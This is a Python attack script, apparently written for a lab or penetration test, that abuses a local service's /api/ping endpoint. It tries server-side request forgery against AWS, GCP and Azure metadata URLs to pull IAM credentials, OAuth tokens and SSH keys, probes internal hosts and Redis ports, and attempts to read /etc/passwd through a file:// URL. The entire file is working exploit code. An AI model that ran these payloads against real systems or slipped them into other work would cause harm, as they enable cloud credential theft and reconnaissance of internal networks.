import requests
import json
import sys

target = "http://127.0.0.1:4001"
ping_endpoint = f"{target}/api/ping"

# Cloud metadata endpoints to check
cloud_metadata_endpoints = [
    # AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key",
    # GCP
    "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
    "http://169.254.169.254/computeMetadata/v1/project/project-id",
    # Azure
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01",
]

print("=" * 60)
print("[+] CLOUD METADATA SSRF TESTING")
print("=" * 60)

for endpoint in cloud_metadata_endpoints:
    try:
        data = {"host": endpoint}
        response = requests.post(ping_endpoint, json=data, timeout=5)
        if response.status_code == 200:
            result = response.json()
            print(f"\n[!] SSRF SUCCESS - {endpoint}")
            print(f"    Command: {result.get('command', 'N/A')}")
            print(f"    Output (first 500 chars): {result.get('stdout', '')[:500]}")
            if result.get('stderr'):
                print(f"    Stderr: {result.get('stderr', '')[:200]}")
        else:
            print(f"[~] No response - {endpoint} (Status: {response.status_code})")
    except Exception as e:
        print(f"[-] Error testing {endpoint}: {str(e)}")

# Try accessing internal services via different ports
print("\n" + "=" * 60)
print("[+] INTERNAL SERVICE ENUMERATION VIA SSRF")
print("=" * 60)

internal_services = [
    "http://127.0.0.1:6379",      # Redis
    "http://127.0.0.1:8080",      # Common HTTP
    "http://127.0.0.1:9000",      # Debug/Dev server
    "http://localhost:6379",
    "http://10.0.0.1:80",
    "http://10.0.0.2:80",
    "http://172.16.0.1:80",
    "http://172.16.0.2:80",
]

for service in internal_services:
    try:
        data = {"host": service}
        response = requests.post(ping_endpoint, json=data, timeout=5)
        if response.status_code == 200:
            print(f"[!] Accessible via ping: {service}")
            # The ping command output won't show service content, just network reachability
    except Exception as e:
        pass

# Try URL redirecting SSRF (some SSRFs allow protocol switching)
print("\n" + "=" * 60)
print("[+] PROTOCOL SWITCHING TESTS")
print("=" * 60)

protocols = [
    "http://127.0.0.1:80",
    "ftp://127.0.0.1/",
    "file:///etc/passwd",
]

for proto in protocols:
    try:
        data = {"host": proto}
        response = requests.post(ping_endpoint, json=data, timeout=5)
        if response.status_code == 200:
            result = response.json()
            print(f"[!] Protocol test - {proto}")
            print(f"    Stdout preview: {result.get('stdout', '')[:300]}")
    except Exception as e:
        pass

print("\n[*] Cloud metadata and internal service enumeration complete")
